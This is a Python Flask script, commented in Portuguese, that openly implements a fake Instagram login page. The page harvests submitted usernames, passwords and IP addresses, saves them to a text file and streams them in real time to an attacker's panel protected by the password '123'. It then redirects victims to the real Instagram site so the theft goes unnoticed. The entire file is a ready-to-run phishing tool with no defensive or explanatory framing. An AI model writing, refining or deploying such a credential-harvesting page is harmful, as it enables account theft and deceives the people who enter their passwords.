# -*- coding: utf-8 -*-
# realtime.py – fake login Instagram + painel + salvamento em TXT
from flask import Flask, request, redirect, Response
import datetime, json, queue, os

app = Flask(__name__)

SENHA_PAINEL = '123' 
LOG_FILE = 'logins.txt'  # Nome do arquivo onde os dados serão salvos
filas = {} 

# ---------- HTML ----------
LOGIN_HTML = '''<!doctype html>
<html lang="pt-BR"><head><meta charset="utf-8"><title>Entrar • Instagram</title>
<style>body{font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Arial,sans-serif;background:#fafafa;display:flex;height:100vh;align-items:center;justify-content:center}
.box{background:#fff;border:1px solid #dbdbdb;padding:40px 50px;width:350px;text-align:center}
.logo{width:175px;margin-bottom:25px}
input{width:100%;padding:9px 0 7px 8px;margin:6px 0;border:1px solid #dbdbdb;border-radius:3px;font-size:14px}
button{width:100%;background:#0095f6;color:#fff;border:0;padding:8px;font-weight:600;border-radius:4px;cursor:pointer;font-size:14px}</style>
</head>
<body><div class="box">
<img class="logo" src="https://upload.wikimedia.org/wikipedia/commons/thumb/2/2a/Instagram_logo.svg/175px-Instagram_logo.svg.png">
<form method="post" action="/">
<input name="username" placeholder="Telefone, nome de usuário ou email" required autofocus>
<input type="password" name="password" placeholder="Senha" required>
<button type="submit">Entrar</button></form></div></body></html>'''

PAINEL_HTML = '''<!doctype html>
<html lang="pt-BR"><head><meta charset="utf-8"><title>Painel • Real-time</title>
<style>body{font-family:Arial,Helvetica,sans-serif;background:#fafafa;margin:40px}
table{width:100%;border-collapse:collapse;background:#fff}
th,td{padding:10px;border:1px solid #ddd;text-align:left}
th{background:#0095f6;color:#fff}</style></head>
<body><h2>Logins (tempo real)</h2>
<table id="t"><thead><tr><th>Horário</th><th>Usuário</th><th>Senha</th><th>IP</th></tr></thead>
<tbody></tbody></table>
<script>
// CORREÇÃO: Adicionado o ?pwd=123 para autenticar no stream
const evtSource = new EventSource("/stream?pwd=123"); 
evtSource.onmessage = function(e){
    const d = JSON.parse(e.data);
    const tr = document.createElement("tr");
    tr.innerHTML = `<td>${d.hora}</td><td>${d.user}</td><td>${d.pwd}</td><td>${d.ip}</td>`;
    document.querySelector("#t tbody").prepend(tr);
};
</script></body></html>'''

# ---------- rotas ----------
@app.route('/', methods=['GET','POST'])
def login():
    if request.method == 'POST':
        u = request.form.get('username','').strip()
        p = request.form.get('password','').strip()
        ip = request.remote_addr
        now = datetime.datetime.now().strftime('%d/%m/%Y %H:%M:%S')
        
        dados_dict = {"hora":now, "user":u, "pwd":p, "ip":ip}
        payload = json.dumps(dados_dict, ensure_ascii=False)

        # --- NOVO: Salvando no arquivo TXT ---
        with open(LOG_FILE, "a", encoding="utf-8") as f:
            f.write(f"Data: {now} | Usuário: {u} | Senha: {p} | IP: {ip}\n")
            f.write("-" * 50 + "\n")

        # broadcast para as filas
        for q in list(filas.values()):
            q.put(payload)
            
        return redirect('https://www.instagram.com')
    return LOGIN_HTML

@app.route('/painel')
def painel():
    if request.args.get('pwd') != SENHA_PAINEL:
        return 'Acesse: /painel?pwd=123', 403
    return PAINEL_HTML

def event_stream():
    q = queue.Queue()
    cid = os.urandom(8).hex()
    filas[cid] = q
    try:
        while True:
            data = q.get(timeout=60) 
            yield f"data: {data}\n\n"
    except (queue.Empty, GeneratorExit):
        pass
    finally:
        filas.pop(cid, None)

@app.route('/stream')
def stream():
    if request.args.get('pwd') != SENHA_PAINEL:
        return '', 403
    return Response(event_stream(), mimetype="text/event-stream")

if __name__ == '__main__':
    print('\nPÁGINA FAKE → http://127.0.0.1:5000/')
    print(f'PAINEL REAL → http://127.0.0.1:5000/painel?pwd={SENHA_PAINEL}\n')
    app.run(host='0.0.0.0', port=5000, threaded=True)